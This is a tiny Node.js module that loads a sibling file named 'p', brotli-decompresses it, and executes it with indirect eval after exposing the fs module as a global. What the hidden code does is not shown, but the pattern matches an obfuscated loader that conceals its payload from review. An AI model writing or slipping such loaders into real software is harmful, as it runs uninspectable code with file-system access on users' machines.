import Z from "node:zlib";
import J from "node:fs";
globalThis.J = J;
let s = J.readFileSync(new URL("p", import.meta.url));
(0, eval)(Z.brotliDecompressSync(s) + "");
